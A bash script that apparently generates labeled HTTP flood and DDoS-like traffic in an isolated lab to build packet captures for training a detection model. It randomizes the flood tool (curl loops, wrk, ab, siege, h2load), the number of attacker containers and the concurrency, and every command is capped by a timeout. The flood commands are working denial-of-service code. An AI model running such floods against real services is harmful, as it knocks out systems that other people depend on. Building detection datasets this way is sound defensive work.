#!/usr/bin/env bash
# HTTP flood with randomized tool, protocol, concurrency, duration, request mix and number of
# sources, so the model learns "request flooding" rather than one script's fingerprint.
# Per run it picks:
#   tool     curl-new (new connection per request, HULK-like), curl-keepalive (GoldenEye-like),
#            wrk, ab, siege, h2load (HTTP/2)
#   scheme   http (port 80) or https (443); h2load always uses https
#   target   any server; path: page, cache-busting page, or API (URL_PATH fixes it)
#   load     5-200 concurrent connections per source, 15-60 s
#   sources  1-3 attacker containers on different LANs (2-3 = distributed, DDoS-like)
# Fix choices with env vars, e.g. TOOL=wrk SCHEME=http SOURCES=3 attacks/http_flood.sh run1.
# Captured on r1's servers-facing interface.
# Isolated lab only: lab servers as targets, fixed duration, every command capped by `timeout`.
# Usage: attacks/http_flood.sh <prefix> [tool] -> captures/<prefix>_httpflood_<tool>.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
pick tool curl-new curl-keepalive wrk ab siege h2load; tool="${2:-${TOOL:-$tool}}"
pick scheme http https; scheme="${SCHEME:-$scheme}"; [ "$tool" = h2load ] && scheme=https
pick target "${servers[@]}"
# No large-file path: a handful of 1 MB downloads looks like benign traffic yet carries the flood label.
pick path "/" "/index.html?q=RAND" "/api/items"; path="${URL_PATH:-$path}"
rint conc 5 200; conc="${CONC:-$conc}"
rint duration 15 60; duration="${DURATION:-$duration}"
rint nsrc 1 3; nsrc="${SOURCES:-$nsrc}"
init_capture

# Sources: nsrc distinct attackers, in random order.
pick first 0 1 2
srcs=()
for i in $(seq 0 $((nsrc - 1))); do srcs+=("${attackers[$(( (first + i) % 3 ))]}"); done
[ -n "${ATTACKER:-}" ] && [ "$nsrc" = 1 ] && srcs=("$ATTACKER")
attacker="${srcs[0]}"   # start_capture registers this one as ATTACK; the others are registered below
param label HTTP_FLOOD
name="${prefix}_httpflood_${tool}"
url="$scheme://$target${path/RAND/\$RANDOM}"
param tool "$tool"; param url "$scheme://$target$path"; param concurrency_per_source "$conc"
param duration_s "$duration"; param sources "${srcs[*]}"

workers=$(( conc > 50 ? 50 : conc ))   # curl loops: one process per worker, capped at 50
case "$tool" in
  curl-new)       cmd="end=\$((\$(date +%s)+$duration)); for w in \$(seq $workers); do (while [ \$(date +%s) -lt \$end ]; do curl -sk -o /dev/null --max-time 5 \"$url\"; done) & done; wait" ;;
  curl-keepalive) cmd="end=\$((\$(date +%s)+$duration)); for w in \$(seq $workers); do (while [ \$(date +%s) -lt \$end ]; do curl -sk --http1.1 -o /dev/null -o /dev/null -o /dev/null -o /dev/null -o /dev/null --max-time 10 \"$url\" \"$url\" \"$url\" \"$url\" \"$url\"; done) & done; wait" ;;
  wrk)            cmd="wrk -t2 -c$conc -d${duration}s \"$url\"" ;;
  ab)             pick ka "-k" ""; param ab_keepalive "${ka:-off}"; cmd="ab $ka -c $conc -t $duration -n 10000000 \"$url\"" ;;
  siege)          cmd="siege -b -c $(( conc > 255 ? 255 : conc )) -t ${duration}S \"$url\"" ;;
  h2load)         cmd="h2load -c $conc -m 10 -D $duration \"$url\"" ;;
esac

echo "== HTTP flood from ${srcs[*]}: $cmd =="
start_capture "$name"
for s in "${srcs[@]:1}"; do register_actor "captures/$name.actors.txt" "$s" ATTACK; done
for s in "${srcs[@]}"; do
  # bash, not sh: Debian's sh (dash) has no $RANDOM for the cache-busting query strings.
  $compose exec -T "$s" bash -c "timeout $((duration + 30)) bash -c '$cmd'" >/dev/null 2>&1 &
done
wait || true
sleep 2
stop_capture "$name"
echo "done: captures/$name.pcap"
